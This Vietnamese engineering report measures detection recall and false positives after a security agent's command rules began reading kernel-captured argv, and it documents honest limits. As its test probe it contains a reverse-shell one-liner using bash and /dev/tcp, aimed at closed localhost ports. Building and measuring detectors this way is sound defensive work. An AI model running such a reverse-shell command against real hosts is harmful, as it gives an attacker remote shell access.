# Recall phát hiện sau khi nối luật đọc argv kernel — 2026-11-27

Đo **hệ quả thật** của việc cho luật command-behavior đọc `process.exec_observed.command_line`
(argv bắt trong kernel) thay vì chỉ `process.command_line_observed` (đường chụp /proc):
tiến trình NGẮN — vốn bị đường chụp bỏ lỡ 17–26% — giờ có được phát hiện không, và có
làm tăng báo nhầm (false positive) không.

Nối dây: [command_line.py](../../apps/api/src/aegisx_api/detection/rules/command_line.py)
(`_evidence` + `event_types` nhận cả hai nguồn). Tiền đề bắt argv 100%:
[2026-11-22-kernel-argv-capture.md](2026-11-22-kernel-argv-capture.md).

## Hồ sơ lần đo

- Host kernel `7.2.8-200.fc44.x86_64`, agent **Enhanced realtime healthy** (eBPF thật,
  root), PostgreSQL thật, **engine chạy trên pipeline ingest sống** (không phải engine rời).
- **Positive:** tiến trình benign hình-dạng-reverse-shell, cực ngắn:
  `bash -c 'bash -i >& /dev/tcp/127.0.0.1/<port> 0>&1'` tới **cổng localhost đóng**
  (bị từ chối tức thì — không có shell, không phát tán; đúng phương pháp của
  `labs/detection-measure`), mỗi probe một cổng duy nhất để truy vết.
- Kiểm tra từng probe: có `exec_observed` kèm argv (bắt) chưa, và có **Detection** trỏ
  tới event đó chưa (phát hiện), và phát hiện đến **qua đường argv kernel** không
  (reason chứa "in-kernel argv").
- Không chạy mã độc thật.

## Kết quả

| Chỉ số | Giá trị |
|---|---|
| Probe tiêm | 80 |
| Bắt argv (`exec_observed`) | **80/80 = 1,000** |
| **PHÁT HIỆN (có Detection)** | **80/80 = 1,000** |
| Trong đó qua đường argv kernel | **80/80** |
| **False-positive từ luật command trên exec benign** | **0** / ~4274 exec benign (20 phút) |

## Đọc đúng con số — và tương phản

- **Phát hiện reverse shell tiến trình ngắn = 100% (80/80)** qua argv kernel. So với đường
  chụp /proc đo trước (tiến trình ngắn recall **0,74–0,83**, xem
  [2026-11-16](2026-11-16-detection-measurement.md)): đây đúng là phần recall mà kernel-argv
  **vá được** — biến "bắt argv 100%" thành **phát hiện thật** cho tiến trình ngắn.
- **Không phát sinh báo nhầm:** luật command bắt theo **cấu trúc**, nên trên ~4274 exec
  benign (systemd, crun, podman, git, pg_isready…) có **0** lần luật command khớp nhầm.
- (Ghi chú trung thực: có 393 Detection `EXEC_FD_PATH` trên các exec hệ thống — đó là
  **luật khác, có sẵn từ trước** trong `execution.py`, không phải thay đổi này; nó ồn trên
  container runtime và đáng xem lại riêng. Thay đổi này **không** thêm luật đó.)

## Ranh giới (giữ trung thực)

- Đo live cho **reverse shell** (`BASH_SOCKET_SHELL_V1`). **21 luật command còn lại** đã được
  chứng minh chạy trên `exec_observed` bằng **unit test** (song sinh benign không khớp, exec
  không bắt được argv thì trơ), **chưa** đo live từng luật (đo đòi chạy lệnh nguy hiểm thật).
- **Auto-chặn:** giờ ĐÃ có bằng chứng recall tiến trình ngắn + FP≈0 cho reverse shell, nhưng
  trước khi arm nên có FP trên dải luật rộng hơn và chạy đủ lâu. Vẫn để **tắt** cho tới khi
  chốt ngưỡng an toàn — root mở *khả năng*, không tự *arm*.

## Phương pháp (tái lập)

`measure_kernel_detection.py`: tiêm N probe (cổng duy nhất), chờ ingest+detect, đối chiếu
Event↔Detection. Lệnh: `python measure_kernel_detection.py 80 30000`.
